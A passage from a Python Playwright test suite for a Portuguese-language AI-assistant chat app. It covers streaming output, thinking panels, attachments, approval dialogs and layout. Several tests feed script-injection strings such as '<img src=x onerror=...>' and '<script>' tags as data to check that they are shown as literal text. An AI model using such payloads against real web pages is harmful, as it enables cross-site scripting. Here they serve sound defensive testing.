        self.page.get_by_role('button',name='Tentar novamente',exact=True).click()
        self.page.wait_for_function('!document.getElementById("runtimeFields").disabled')
        self.assertEqual(self.page.locator('#runtimeContext').input_value(),'32768')
        self.assertEqual(self.errors,[])

    def test_at_menu_selects_workflows_by_keyboard_and_refreshes_catalog(self):
        self.page.locator('#input').fill('Use @review')
        self.page.wait_for_function('document.querySelector("#toolMentions [role=option]")?.textContent.includes("review-code")')
        self.assertIn('Skills',self.page.locator('#toolMentions').inner_text())
        self.page.locator('#input').press('Enter')
        self.assertEqual(self.page.locator('#input').input_value(),'Use @review-code ')
        self.assertFalse(self.page.evaluate('Boolean(window.__finish)'))
        self.page.evaluate("pywebview.api.listar_skills=async()=>({skills:[{name:'design',description:'Criar interfaces'}],errors:[]})")
        self.page.locator('#input').fill('@des')
        self.page.wait_for_function('document.querySelector("#toolMentions [role=option]")?.textContent.includes("design")')
        self.page.locator('#toolMentions [role=option]').click()
        self.assertEqual(self.page.locator('#input').input_value(),'@design ')
        self.assertEqual(self.errors,[])

    def test_composer_menu_exposes_existing_thinking_control(self):
        self.page.locator('#toolsMenuBtn').click()
        control = self.page.locator('#toolsMenu #thinkingSelect')
        self.assertTrue(control.is_visible())
        self.assertEqual(self.page.locator('#thinkingSelect').count(), 1)
        self.page.evaluate("document.getElementById('thinkingSelect').append(new Option('Desligado','desligado'))")
        control.select_option('desligado')
        self.assertEqual(self.page.evaluate('__calls.filter(c=>c.action==="thinking").at(-1).value'), 'desligado')
        self.page.screenshot(path=str(ROOT/'.runtime/thinking-menu.png'))
        self.assertEqual(self.errors, [])

    def test_settings_can_unload_model_and_display_failure(self):
        self.page.evaluate('__runtime.loaded=true')
        self.page.locator('#openSettings').click()
        self.page.wait_for_function('document.getElementById("localModelSelect").options.length === 1')
        self.page.wait_for_function('!document.getElementById("unloadModel").disabled')
        self.page.locator('#unloadModel').click()
        self.page.wait_for_function('document.getElementById("runtimeStatus").textContent.includes("Modelo descarregado")')
        self.assertEqual(self.page.evaluate('__calls.filter(c=>c.action==="model_unload").length'), 1)
        self.page.evaluate("pywebview.api.descarregar_modelo=async()=>({ok:false,error:'Geração ativa'})")
        self.page.locator('#unloadModel').click()
        self.page.wait_for_function('document.getElementById("runtimeStatus").textContent.includes("Geração ativa")')
        self.assertFalse(self.page.locator('#unloadModel').is_disabled())
        self.assertFalse(self.page.locator('#saveRuntime').is_disabled())
        self.assertEqual(self.errors, [])

    def test_thinking_is_visible_and_collapsible_during_generation(self):
        self.start_generation()
        self.page.evaluate("vernaUI.onPensamento({texto:'Checking the Spotify tool.'})")
        thought = self.page.locator('.thinking-stream-text')
        self.page.wait_for_function("document.querySelector('.thinking-stream-text')?.textContent.includes('Checking the Spotify tool.')")
        self.assertTrue(thought.is_visible())
        toggle = self.page.locator('.thinking-stream-summary')
        self.assertEqual(toggle.get_attribute('aria-expanded'), 'true')
        toggle.click()
        self.assertEqual(toggle.get_attribute('aria-expanded'), 'false')
        self.page.wait_for_function("getComputedStyle(document.querySelector('.thinking-stream-text')).opacity === '0'")
        toggle.click()
        self.assertEqual(toggle.get_attribute('aria-expanded'), 'true')
        self.page.wait_for_function("getComputedStyle(document.querySelector('.thinking-stream-text')).opacity === '1'")
        self.assertTrue(thought.is_visible())
        self.assertEqual(self.page.locator('.msg-stream').count(), 0)
        self.page.evaluate("window.__finish('Done')")
        self.page.wait_for_function("!document.body.classList.contains('busy')")
        self.assertEqual(self.errors, [])

    def test_completed_thinking_survives_history_refresh_and_stays_collapsible(self):
        self.start_generation()
        self.page.evaluate("""() => {
            vernaUI.onPensamento({texto:'First thought. '});
            vernaUI.onPensamento({texto:'Last thought.'});
            window.__finish('Done');
        }""")
        self.page.wait_for_function("!document.body.classList.contains('busy')")
        self.page.evaluate("carregarMensagens(__messages)")
        thought = self.page.locator('.thinking-stream-text')
        self.assertEqual(thought.text_content(), 'First thought. Last thought.')
        toggle = self.page.locator('.thinking-stream-summary')
        self.assertTrue(toggle.is_visible())
        self.assertEqual(toggle.get_attribute('aria-controls'), thought.get_attribute('id'))
        toggle.click()
        self.assertEqual(toggle.get_attribute('aria-expanded'), 'false')
        self.page.evaluate("carregarMensagens(__messages)")
        self.assertEqual(toggle.get_attribute('aria-expanded'), 'false')
        toggle.click()
        self.assertEqual(toggle.get_attribute('aria-expanded'), 'true')
        self.assertTrue(self.page.evaluate("document.querySelector('.msg-thinking').nextElementSibling.classList.contains('msg-assistant')"))
        self.page.evaluate("vernaUI.onPensamento({texto:'Late thought'})")
        self.assertEqual(thought.text_content(), 'First thought. Last thought.')
        self.assertEqual(self.page.locator('.msg-thinking').count(), 1)
        self.assertEqual(self.errors, [])

    def test_collapsed_thinking_keeps_receiving_streamed_chunks(self):
        self.start_generation()
        self.page.evaluate("vernaUI.onPensamento({texto:'First. '})")
        toggle = self.page.locator('.thinking-stream-summary')
        toggle.click()
        self.page.evaluate("vernaUI.onPensamento({texto:'Second.'})")
        self.page.wait_for_function("document.querySelector('.thinking-stream-text').textContent === 'First. Second.'")
        self.assertEqual(toggle.get_attribute('aria-expanded'), 'false')
        self.page.evaluate("window.__finish('Done')")
        self.page.wait_for_function("!document.body.classList.contains('busy')")
        toggle.click()
        self.assertEqual(toggle.get_attribute('aria-expanded'), 'true')
        self.assertEqual(self.errors, [])

    def test_tool_details_open_in_panel_follow_result_and_return_to_execution(self):
        self.page.evaluate('''() => {
            vernaUI.onToolStart({nome:'spotify',args:'{"action":"search","query":"Feitiço Anitta"}',call_id:'details-case'});
            vernaContext.open('activity');
            document.querySelector('.execution-event').open=true;
        }''')
        self.page.get_by_role('button', name='Abrir detalhes no painel', exact=True).click()
        self.assertTrue(self.page.locator('#operationDetails').is_visible())
        self.assertTrue(self.page.locator('#executionPanel').is_hidden())
        self.assertIn('Feitiço Anitta', self.page.locator('#operationDetails pre').first.text_content())
        self.page.evaluate('''vernaUI.onToolResult({nome:'spotify',call_id:'details-case',status:'returned',resultado:'<script>window.__detailsXss=true</script> found track'})''')
        self.page.wait_for_function('document.querySelector("#operationDetails pre:last-child").textContent.includes("found track")')
        self.assertEqual(self.page.locator('#operationDetails script').count(), 0)
        self.assertFalse(self.page.evaluate('!!window.__detailsXss'))
        self.page.get_by_role('button',name='Voltar à execução',exact=True).click()
        self.assertTrue(self.page.locator('#operationDetails').is_hidden())
        self.assertTrue(self.page.locator('#executionPanel').is_visible())
        self.page.evaluate('''() => {
            vernaInbox.open();
            vernaContext.operation(document.querySelector('.execution-event'));
        }''')
        self.assertTrue(self.page.locator('#operationDetails').is_visible())
        self.assertTrue(self.page.locator('#activityInbox').is_hidden())
        self.page.evaluate('''() => {
            conversaAtivaId=2;
            window.dispatchEvent(new CustomEvent('verna:conversation',{detail:{id:2}}));
            vernaContext.open('activity');
        }''')
        self.assertTrue(self.page.locator('#operationDetails').is_hidden())
        self.assertEqual(self.page.locator('#operationDetails pre').last.text_content(), '')
        self.assertTrue(self.page.locator('#executionPanel').is_visible())
        self.assertEqual(self.errors, [])

    def test_motion_only_applies_to_new_messages_and_respects_os_preference(self):
        self.assertEqual(self.page.locator('#chatScroll .msg-arriving').count(), 0)
        self.page.emulate_media(reduced_motion='no-preference')
        self.page.evaluate("addMessage('assistant', 'New arrival')")
        style = self.page.locator('.msg-arriving').evaluate('(e)=>getComputedStyle(e).animationName')
        self.assertEqual(style, 'verna-arrive')
        self.page.emulate_media(reduced_motion='reduce')
        style = self.page.locator('.msg-arriving').evaluate('(e)=>getComputedStyle(e).animationName')
        self.assertEqual(style, 'none')
        self.assertEqual(self.errors, [])

    def test_load_earlier_fetches_bounded_page(self):
        self.page.locator('#loadEarlierMessages').click()
        self.page.wait_for_function('historyOffset === 10')
        self.assertEqual(self.page.locator('#chatScroll [data-message-index]').count(), 240)
        self.assertEqual(self.page.locator('[data-message-index="10"]').get_attribute('data-message-id'), '11')
        calls = self.page.evaluate('__calls.filter(c=>c.action==="conversation_messages")')
        self.assertEqual(calls[-1]['args']['limit'], 120)
        self.assertEqual(self.errors, [])

    def test_message_navigation_awaits_history_fetch(self):
        self.page.evaluate('vernaMessages.navigate({conversation_id:1,message_index:0})')
        self.page.wait_for_function('historyOffset === 0')
        self.assertEqual(self.page.locator('[data-message-index="0"]').count(), 1)
        self.assertEqual(self.page.locator('#chatScroll [data-message-index]').count(), 250)
        self.assertEqual(self.errors, [])

    def test_recovery_restores_anchor_outside_initial_page(self):
        self.page.evaluate('''() => {
            renderedConversation=null;readingPositions.delete(1);
            carregarMensagens(__messages.slice(130), {position:{follow:false,anchor_id:5,anchor_offset:20,top:0}}, {offset:130,total:250});
        }''')
        self.page.wait_for_function('historyOffset <= 4')
        self.assertEqual(self.page.locator('[data-message-id="5"]').count(), 1)
        self.assertFalse(self.page.evaluate('followLatest'))
        self.assertEqual(self.errors, [])

    def test_stream_rejects_other_request_and_conversation(self):
        self.start_generation()
        self.emit('Hello ')
        self.emit('OLD REQUEST', request='old')
        self.emit('OTHER CONVERSATION', cid=2)
        self.page.evaluate("vernaUI.onTexto({kind:'reset',request_id:'stale',conversation_id:1,ui_request_id:-1})")
        self.emit('Hiro')
        self.assertEqual(self.page.locator('.msg-stream').inner_text(), 'Hello Hiro')
        self.assertEqual(self.errors, [])

    def test_stream_preview_treats_markup_as_text(self):
        self.start_generation()
        self.emit('<img src=x onerror="window.__xss=true"><script>window.__xss=true</script>')
        self.assertEqual(self.page.locator('.msg-stream img,.msg-stream script').count(), 0)
        self.assertFalse(self.page.evaluate('!!window.__xss'))

    def test_long_stream_batches_tokens_without_loss_and_ignores_late_cancelled_data(self):
        self.start_generation()
        text = 'ação 🎨 Blender model. ' * 5000
        self.page.evaluate('''text => {
            for(let i=0;i<text.length;i+=73) vernaUI.onTexto({kind:'delta',request_id:'current',
                conversation_id:1,ui_request_id:activeTextGeneration,text:text.slice(i,i+73)});
        }''', text)
        self.page.wait_for_function('document.querySelector(".msg-stream .bubble")?.textContent.length > 100000')
        self.assertEqual(self.page.locator('.msg-stream .bubble').text_content(), text)
        self.page.locator('#autonomoCancelBtn').click()
        self.page.wait_for_function("!document.body.classList.contains('busy')")
        self.emit('late response must not reappear')
        self.assertEqual(self.page.locator('.msg-stream').count(), 0)
        self.assertEqual(self.errors, [])

    def test_final_response_replaces_preview_once_and_syncs_ids(self):
        self.start_generation()
        self.emit('Final answer')
        self.page.evaluate("__finish('Final answer')")
        self.page.wait_for_function("!document.body.classList.contains('busy')")
        self.assertEqual(self.page.locator('.msg-stream').count(), 0)
        self.assertEqual(self.page.locator('.msg-assistant .message-content').filter(has_text='Final answer').count(), 1)
        row = self.page.locator('[data-message-index="251"]')
        self.assertEqual(row.get_attribute('data-message-id'), '252')
        self.assertEqual(self.errors, [])

    def test_cancel_clears_preview_and_unlocks_composer(self):
        self.start_generation()
        self.emit('Partial answer')
        self.page.locator('#autonomoCancelBtn').click()
        self.page.wait_for_function("!document.body.classList.contains('busy')")
        self.assertEqual(self.page.locator('.msg-stream').count(), 0)
        self.assertTrue(self.page.locator('#input').is_enabled())
        self.assertEqual(self.errors, [])

    def test_sent_image_is_visible_immediately_and_after_history_reload(self):
        self.page.evaluate('''(thumbnail) => {
          const file={path:'C:/fixture/Idle.png',name:'Idle.png',kind:'image',supported:true,
            thumbnail};
          __attachmentMeta[file.path]=file; vernaFiles.add(file);
        }''', 'data:image/png;base64,'+base64.b64encode((ROOT/'App/ui/verna-logo.png').read_bytes()).decode())
        self.page.locator('#input').fill('is this you?')
        self.page.locator('#sendBtn').click()
        image=self.page.locator('.msg-user .message-file-image img')
        image.wait_for()
        self.page.wait_for_function("document.querySelector('.message-file-image img')?.naturalWidth > 0")
        self.assertEqual(image.get_attribute('alt'),'Idle.png')
        self.assertNotIn('📎',self.page.locator('.msg-user').last.inner_text())
        self.page.evaluate("__finish('Done')")
        self.page.wait_for_function("!document.body.classList.contains('busy')")
        self.page.evaluate('carregarMensagens(__messages.slice(-2))')
        self.page.locator('.msg-user .message-file-image img').wait_for()
        self.page.set_viewport_size({'width':390,'height':844})
        if self.page.locator('#toggleSidebar').get_attribute('aria-expanded') == 'true':
            self.page.locator('#toggleSidebar').click()
        self.page.locator('.message-file-image').scroll_into_view_if_needed()
        self.page.screenshot(path=str(ROOT/'screenshots/attachment-image-mobile.png'))
        self.assertLessEqual(self.page.locator('.message-file-image').bounding_box()['width'],390)
        self.assertEqual(self.errors,[])

    def test_text_attachment_shows_literal_excerpt(self):
        self.page.evaluate('''() => {
          const file={path:'C:/fixture/message.txt',name:'message.txt',kind:'text',supported:true,
            text_preview:'<script>alert(1)</script>\\nO texto que colei'};
          vernaFiles.add(file);
        }''')
        self.page.locator('#input').fill('Leia isso')
        self.page.locator('#sendBtn').click()
        text=self.page.locator('.message-file-text pre')
        self.assertIn('O texto que colei',text.inner_text())
        self.assertIn('<script>',text.inner_text())
        self.assertEqual(self.page.locator('.message-file-text script').count(),0)
        self.assertEqual(self.page.locator('.message-file-image').count(),0)
        self.page.evaluate("__finish('Done')")
        self.page.wait_for_function("!document.body.classList.contains('busy')")
        self.assertEqual(self.page.locator('#attachChips .attach-chip').count(),0)

    def test_pasted_plain_text_remains_visible_text_without_file_card(self):
        self.context.grant_permissions(['clipboard-read','clipboard-write'])
        self.page.evaluate("navigator.clipboard.writeText('Texto que eu colei\\nSegunda linha')")
        self.page.locator('#input').focus()
        self.page.keyboard.press('Control+v')
        self.page.wait_for_function("document.querySelector('#input').value.includes('Segunda linha')")
        self.page.locator('#sendBtn').click()
        self.assertIn('Texto que eu colei',self.page.locator('.msg-user').last.inner_text())
        self.assertEqual(self.page.locator('.message-files').count(),0)
        self.page.evaluate("__finish('Done')")
        self.page.wait_for_function("!document.body.classList.contains('busy')")

    def test_pasted_image_becomes_image_preview_in_sent_message(self):
        self.page.evaluate('''async (data) => {
          const blob=await (await fetch(data)).blob();
          const clipboard=new DataTransfer();
          clipboard.items.add(new File([blob],'pasted.png',{type:'image/png'}));
          document.querySelector('#input').dispatchEvent(new ClipboardEvent('paste',{clipboardData:clipboard,bubbles:true,cancelable:true}));
        }''','data:image/png;base64,'+base64.b64encode((ROOT/'App/ui/verna-logo.png').read_bytes()).decode())
        self.page.locator('#attachChips .attach-thumbnail').wait_for()
        self.page.locator('#sendBtn').click()
        self.page.locator('.msg-user .message-file-image img').wait_for()
        self.assertEqual(self.page.locator('.msg-user .message-file-label').inner_text(),'pasted.png')
        self.page.evaluate("__finish('Done')")
        self.page.wait_for_function("!document.body.classList.contains('busy')")
        self.assertEqual(self.errors,[])

    def test_saved_missing_attachment_keeps_clickable_filename(self):
        self.page.evaluate("carregarMensagens([{id:777,role:'user',content:'Arquivo antigo',attachments:[{path:'C:/missing.png',name:'missing.png'}]}])")
        self.assertEqual(self.page.locator('.message-file-label').inner_text(),'missing.png')
        self.assertEqual(self.errors,[])

    def test_ctrl_s_stops_and_keeps_next_message_draft(self):
        self.start_generation()
        self.emit('Partial answer')
        self.page.locator('#input').fill('Continue from there')
        self.page.keyboard.press('Control+s')
        self.page.wait_for_function("!document.body.classList.contains('busy')")
        self.assertEqual(self.page.locator('#input').input_value(), 'Continue from there')
        self.assertTrue(self.page.locator('#sendBtn').is_enabled())
        self.assertEqual(self.errors, [])

    def stop_turn(self, status='cancelled'):
        self.start_generation()
        self.emit('Partial answer')
        self.page.evaluate('(status)=>{__lastTurn={status,ran:true,running:false};}', status)
        self.page.locator('#autonomoCancelBtn').click()
        self.page.wait_for_function("!document.body.classList.contains('busy')")

    def settle(self):
        # check() asks the bridge once; the mock answers at once, so a short wait is enough.
        self.page.wait_for_timeout(150)

    def test_stopped_answer_offers_continue_that_sends_through_the_composer(self):
        self.stop_turn()
        button = self.page.locator('.message-continue-button')
        button.wait_for()
        self.assertEqual(button.count(), 1)
        self.assertTrue(button.is_visible())
        self.assertTrue(button.is_enabled())
        # On the last answer itself, not inside the hover toolbar's "Mais" menu.
        self.assertTrue(button.evaluate("""b => b.closest('.msg') === [...chatScroll.querySelectorAll('.msg-assistant')].at(-1)
            && !b.closest('.message-menu') && !b.closest('.message-actions')"""))
        self.assertEqual(button.locator('svg.ui-icon').count(), 1)
        self.assertEqual(button.get_attribute('aria-label'), 'Continuar')
        note = self.page.locator('#' + button.get_attribute('aria-describedby'))
        self.assertEqual(note.inner_text(), 'Você interrompeu esta resposta.')
        # A draft and a pending attachment survive: resuming sends only "Continuar".
        self.page.evaluate("anexosSelecionados=[{path:'C:/fixture/a.txt',name:'a.txt',nome:'a.txt',kind:'text',supported:true}];renderizarAnexos()")
        self.page.locator('#input').fill('Next draft')
        before = self.page.evaluate('__messages.length')
        button.click()
        self.page.wait_for_function(f"document.body.classList.contains('busy') && __messages.length === {before + 1}")
        self.assertEqual(self.page.evaluate('__messages.at(-1)'),
                         {'id': before + 1, 'role': 'user', 'content': 'Continuar', 'attachments': []})
        self.assertEqual(self.page.locator('.msg-user .message-content').last.inner_text(), 'Continuar')
        self.assertEqual(self.page.locator('#input').input_value(), 'Next draft')
        self.assertEqual(self.page.evaluate('anexosSelecionados.map(a=>a.path)'), ['C:/fixture/a.txt'])
        self.assertEqual(self.page.locator('.message-continue').count(), 0)
        # A normal completed turn leaves nothing to continue.
        self.page.evaluate("__lastTurn={status:'completed',ran:true,running:false};__finish('Rest of the answer')")
        self.page.wait_for_function("!document.body.classList.contains('busy')")
        self.settle()
        self.assertEqual(self.page.locator('.message-continue').count(), 0)
        self.assertEqual(self.errors, [])

    def test_continue_follows_the_latest_turn_when_a_conversation_opens(self):
        reopen = "(turn)=>{__lastTurn=turn;carregarMensagens(__messages.slice(130),null,{offset:130,total:__messages.length});}"
        for status in ('cancelled', 'interrupted', 'incomplete', 'error'):
            with self.subTest(status=status):
                self.page.evaluate(reopen, {'status': status, 'ran': True, 'running': False})
                self.page.locator('.message-continue-button').wait_for()
                self.assertEqual(self.page.locator('.message-continue').count(), 1)
                self.assertEqual(self.page.locator('.message-continue').get_attribute('data-status'), status)
                self.assertEqual(self.page.locator('.message-continue').evaluate("s=>s.closest('.msg').dataset.messageIndex"), '249')
        for turn in ({'status': 'completed', 'ran': True}, {'status': 'cancelled', 'ran': False},
                     {'status': 'resumed', 'ran': True}, {'status': None, 'ran': False}):
            with self.subTest(turn=turn):
                self.page.evaluate(reopen, {**turn, 'running': False})
                self.settle()
                self.assertEqual(self.page.locator('.message-continue').count(), 0)
        # A stopped turn whose last row is the user's own message has no answer to attach to.
        self.page.evaluate("(turn)=>{__lastTurn=turn;carregarMensagens(__messages.slice(130,249),null,{offset:130,total:249});}",
                           {'status': 'cancelled', 'ran': True, 'running': False})
        self.settle()
        self.assertEqual(self.page.locator('.message-continue').count(), 0)
        # Another turn of this conversation still running (terminal, routine): shown but disabled.
        self.page.evaluate(reopen, {'status': 'incomplete', 'ran': True, 'running': True})
        self.page.locator('.message-continue-button').wait_for()
        self.assertTrue(self.page.locator('.message-continue-button').is_disabled())
        self.assertEqual(self.errors, [])

    def test_continue_rechecks_the_conversation_before_sending(self):
        self.stop_turn('incomplete')
        button = self.page.locator('.message-continue-button')
        button.wait_for()
        before = self.page.evaluate('__messages.length')
        self.page.evaluate("__lastTurn={status:'incomplete',ran:true,running:true}")
        button.click()
        self.page.locator('.toast-warning').wait_for()
        self.assertEqual(self.page.evaluate('__messages.length'), before)
        self.assertTrue(button.is_disabled())
        self.assertFalse(self.page.evaluate("document.body.classList.contains('busy')"))
        self.assertEqual(self.errors, [])

    def test_continue_works_from_the_keyboard_in_light_and_dark_themes(self):
        self.page.emulate_media(reduced_motion='reduce')  # Theme colors apply without a transition.
        self.stop_turn()
        button = self.page.locator('.message-continue-button')
        button.wait_for()
        for theme in ('dark', 'light'):
            with self.subTest(theme=theme):
                self.page.evaluate('(theme)=>vernaAppearance.set({theme})', theme)
                styles = button.evaluate("""b => { b.focus({focusVisible: true}); const s = getComputedStyle(b);
                    return {color: s.color, outline: s.outlineStyle, text: getComputedStyle(document.body).color}; }""")
                self.assertEqual(styles['color'], styles['text'])
                self.assertEqual(styles['outline'], 'solid')
        before = self.page.evaluate('__messages.length')
        button.focus()
        # Another turn's end re-checks the conversation without taking focus from the button.
        self.page.evaluate("window.dispatchEvent(new Event('verna:request-finished'))")
        self.settle()
        self.assertTrue(button.evaluate('b => b === document.activeElement'))
        self.page.keyboard.press('Enter')
        self.page.wait_for_function(f"__messages.length === {before + 1}")
        self.assertEqual(self.page.evaluate('__messages.at(-1).content'), 'Continuar')
        self.assertEqual(self.errors, [])

    def test_context_uses_server_counts_and_configured_limit(self):
        self.start_generation()
        self.page.evaluate("vernaUI.onTexto({kind:'context',used:120,maximum:4096,conversation_id:1,ui_request_id:activeTextGeneration})")
        self.assertEqual(self.page.locator('#contextUsage').inner_text(), 'ctx 120/4096 | 2.9%')
        self.page.evaluate("__finish('Done')")
        self.page.wait_for_function("!document.body.classList.contains('busy')")
        self.assertIn('120/4096', self.page.locator('#contextUsage').inner_text())

    def test_live_context_shows_generation_speed(self):
        self.start_generation()
        self.page.evaluate("vernaUI.onTexto({kind:'context',used:130,maximum:4096,rate:7.25,conversation_id:1,ui_request_id:activeTextGeneration})")
        self.assertEqual(self.page.locator('#contextUsage').inner_text(), 'ctx 130/4096 | 3.2% | 7.3 tok/s')

    def test_failed_generation_clears_preview(self):
        self.start_generation()
        self.emit('Partial answer')
        self.page.evaluate('__fail()')
        self.page.wait_for_function("!document.body.classList.contains('busy')")
        self.assertEqual(self.page.locator('.msg-stream').count(), 0)
        self.assertTrue(self.page.locator('#sendBtn').is_enabled())

    def test_confirmation_shows_exact_content_and_expires_matching_id(self):
        self.page.evaluate("vernaUI.onConfirmNeeded({id:7,nome:'write_file',args:{path:'C:/project/report.md',conteudo:'<script>bad()</script>'},conversation_id:1,task_id:'task'})")
        self.assertIn('<script>bad()</script>', self.page.locator('#confirmArgs').inner_text())
        self.assertEqual(self.page.locator('#confirmArgs script').count(), 0)
        self.page.evaluate('vernaUI.onConfirmExpired(6)')
        self.assertTrue(self.page.locator('#confirmOverlay').is_visible())
        self.page.evaluate('vernaUI.onConfirmExpired(7)')
        self.assertTrue(self.page.locator('#confirmOverlay').is_hidden())

    def open_confirmation(self, confirm_id=7):
        self.page.evaluate(f"vernaUI.onConfirmNeeded({{id:{confirm_id},nome:'file_ops',args:{{action:'delete',path:'C:/project/old.txt'}},conversation_id:1,task_id:'task-1234567890'}})")
        self.page.locator('#confirmOverlay').wait_for()

    def confirmation_answers(self):
        return self.page.evaluate("__calls.filter(c => c.action === 'confirmation').map(c => [c.id, c.accepted])")

    def test_confirmation_is_modal_and_focuses_the_safe_choice(self):
        self.page.locator('#input').focus()
        self.open_confirmation()
        self.assertTrue(self.page.evaluate("confirmOverlay.matches(':modal')"))
        self.assertEqual(self.page.evaluate('document.activeElement.id'), 'confirmNo')
        self.assertEqual(self.page.locator('#confirmContext').inner_text(), 'Conversa #1 · tarefa task-123')
        self.assertTrue(self.page.title().startswith('Aprovação pendente'))
        for _ in range(6):
            self.page.keyboard.press('Tab')
            self.assertTrue(self.page.evaluate("!!document.activeElement.closest('#confirmOverlay')"))
        self.page.locator('#confirmYes').click()
        self.page.wait_for_function('!confirmOverlay.open')
        self.assertEqual(self.confirmation_answers(), [[7, True]])
        self.assertEqual(self.page.evaluate('document.activeElement.id'), 'input')
        self.assertEqual(self.page.title(), 'Verna')

    def test_escape_denies_the_confirmation_once(self):
        self.open_confirmation()
        self.page.keyboard.press('Escape')
        self.page.wait_for_function('!confirmOverlay.open')
        self.page.locator('#confirmNo').evaluate('button => button.click()')
        self.assertEqual(self.confirmation_answers(), [[7, False]])

    def test_confirmation_appears_above_an_open_panel(self):
        self.page.locator('#openCommands').click()
        self.page.locator('#commandPalette').wait_for()
        self.open_confirmation()
        top = self.page.evaluate("(() => { const r = confirmYes.getBoundingClientRect(); return document.elementFromPoint(r.x + r.width / 2, r.y + r.height / 2).id; })()")
        self.assertEqual(top, 'confirmYes')
        self.page.locator('#confirmConversation').click()
        self.page.wait_for_function('!confirmOverlay.open')
        self.assertEqual(self.confirmation_answers(), [[7, 'conversation']])

    def test_failed_answer_keeps_the_request_open_with_an_error(self):
        self.page.evaluate("() => { window.pywebview.api.responder_confirmacao = async () => { throw new Error('bridge down'); }; }")
        self.open_confirmation()
        self.page.locator('#confirmYes').click()
        self.page.locator('#confirmError').wait_for()
        self.assertTrue(self.page.evaluate('confirmOverlay.open'))
        self.assertEqual(self.page.evaluate('document.activeElement.id'), 'confirmYes')
        self.page.evaluate("() => { window.pywebview.api.responder_confirmacao = async (id, accepted) => { __calls.push({action:'confirmation', id, accepted}); return true; }; }")
        self.page.locator('#confirmYes').click()
        self.page.wait_for_function('!confirmOverlay.open')
        self.assertEqual(self.confirmation_answers(), [[7, True]])

    def test_long_arguments_wrap_inside_the_dialog(self):
        self.page.evaluate("vernaUI.onConfirmNeeded({id:9,nome:'write_file',args:{path:'C:/' + 'pasta-muito-longa/'.repeat(30) + 'arquivo.md',conteudo:'linha\\n'.repeat(400)}})")
        self.page.locator('#confirmOverlay').wait_for()
        sizes = self.page.evaluate("(() => { const a = confirmArgs, m = document.querySelector('#confirmOverlay .modal').getBoundingClientRect(); return {scrollX: a.scrollWidth > a.clientWidth, bottom: m.bottom, height: innerHeight, actions: confirmYes.getBoundingClientRect().bottom}; })()")
        self.assertFalse(sizes['scrollX'])
        self.assertIn('conteudo:\nlinha\nlinha\n', self.page.locator('#confirmArgs').inner_text())
        self.assertNotIn('\\n', self.page.locator('#confirmArgs').inner_text())
        self.assertLessEqual(sizes['bottom'], sizes['height'])
        self.assertLessEqual(sizes['actions'], sizes['height'])

    def test_search_loads_next_page(self):
        self.page.locator('#convSearch').fill('fixture')
        self.page.locator('#sidebarSearchMore').wait_for()
        self.assertEqual(self.page.locator('.search-content-result').count(), 20)
        self.page.locator('#sidebarSearchMore').click()
        self.page.wait_for_function('document.querySelectorAll(".search-content-result").length===22')
        self.assertEqual(self.page.locator('#sidebarSearchMore').count(), 0)
        self.assertEqual(self.errors, [])

    def test_command_palette_paginates_and_escape_closes(self):
        self.page.keyboard.press('Control+k')
        self.page.locator('#commandQuery').fill('fixture')
        self.page.locator('#commandSearchMore').wait_for()
        self.page.locator('#commandSearchMore').click()
        self.page.wait_for_function('!document.querySelector("#commandSearchMore")')
        self.assertGreaterEqual(self.page.locator('#commandResults [role="option"]').count(), 22)
        self.page.keyboard.press('Escape')
        self.assertFalse(self.page.locator('#commandPalette').is_visible())
        self.assertEqual(self.errors, [])

    def test_small_viewport_and_stream_screenshot(self):
        self.page.set_viewport_size({'width':480,'height':800})
        self.page.locator('#toggleSidebar').click()
        self.start_generation()
        self.emit('Texto recebido em tempo real.\nSegunda linha da resposta.')
        self.assertTrue(self.page.locator('.msg-stream').is_visible())
        out = ROOT / '.runtime/quality'
        out.mkdir(parents=True, exist_ok=True)
        self.page.screenshot(path=str(out / 'frontend-stream-mobile.png'), full_page=True)
        self.assertEqual(self.errors, [])

    def test_new_chat_welcome_fills_prompt_without_sending(self):
        self.page.locator('#convNewBtn').click()
        welcome = self.page.locator('#chatWelcome')
        welcome.wait_for(state='visible')
        self.assertEqual(welcome.locator('[data-prompt]').count(), 3)
        welcome.locator('[data-prompt]').first.click()
        self.assertIn('pasta de Downloads', self.page.locator('#input').input_value())
        self.assertEqual(self.page.locator('.msg').count(), 0)
        self.assertFalse(self.page.evaluate("document.body.classList.contains('busy')"))
        self.page.locator('#input').fill('Keep my draft')
        welcome.locator('[data-prompt]').last.click()
        self.assertEqual(self.page.locator('#input').input_value(), 'Keep my draft')
        self.page.locator('#sendBtn').click()
        self.page.wait_for_function('!!window.__finish')
        self.assertTrue(welcome.is_hidden())
        self.page.evaluate("__finish('Done')")
        self.page.wait_for_function("!document.body.classList.contains('busy')")
        self.assertEqual(self.errors, [])

    def test_settings_page_keeps_chat_and_generation_mounted(self):
        self.start_generation()
        self.emit('Streaming before settings. ')
        count = self.page.locator('[data-message-index]').count()
        self.page.locator('#settingsPageTab').click()
        self.assertTrue(self.page.locator('#settingsPage').is_visible())
        self.assertEqual(self.page.locator('#settingsPageTab').get_attribute('aria-pressed'), 'true')
        self.assertTrue(self.page.locator('#conversationView').is_hidden())
        self.assertTrue(self.page.evaluate("document.getElementById('settingsPage').contains(document.getElementById('themePreference'))"))
        self.assertIn('Georgia', self.page.locator('#settingsTitle').evaluate('(node) => getComputedStyle(node).fontFamily'))
        self.assertTrue(self.page.locator('#thinkingSelect').is_hidden())
        self.assertEqual(self.page.locator('#thinkingSelect').count(), 1)
        self.emit('Streaming inside settings.')
        self.page.evaluate("__finish('Completed while changing preferences')")
        self.page.wait_for_function("!document.body.classList.contains('busy')")
        self.page.keyboard.press('Escape')
        self.assertTrue(self.page.locator('#conversationView').is_visible())
        self.assertEqual(self.page.locator('[data-message-index]').count(), count + 1)
        self.assertEqual(self.page.locator('.message-content').filter(has_text='Completed while changing preferences').count(), 1)
        self.assertEqual(self.page.locator('#settingsPageTab').get_attribute('aria-pressed'), 'false')
        self.assertEqual(self.errors, [])

    def header_and_composer_fit(self):
        return self.page.evaluate("""(() => {
          const header = document.querySelector('.chat-header'), vw = innerWidth;
          const offscreen = [...header.children, ...document.querySelector('.composer').children]
            .filter(e => e.offsetParent).some(e => e.getBoundingClientRect().right > vw + 1);
          const input = document.querySelector('#input').getBoundingClientRect().width;
          const rem = parseFloat(getComputedStyle(document.documentElement).fontSize);
          return {overflow: header.scrollWidth > header.clientWidth + 1 || offscreen, inputRem: input / rem,
            width: header.clientWidth, scroll: header.scrollWidth, rem, font: getComputedStyle(header).font,
            children: [...header.children].map(e=>[e.id, e.offsetWidth])};
        })()""")

    def test_large_scale_keeps_header_and_composer_inside_a_narrow_window(self):
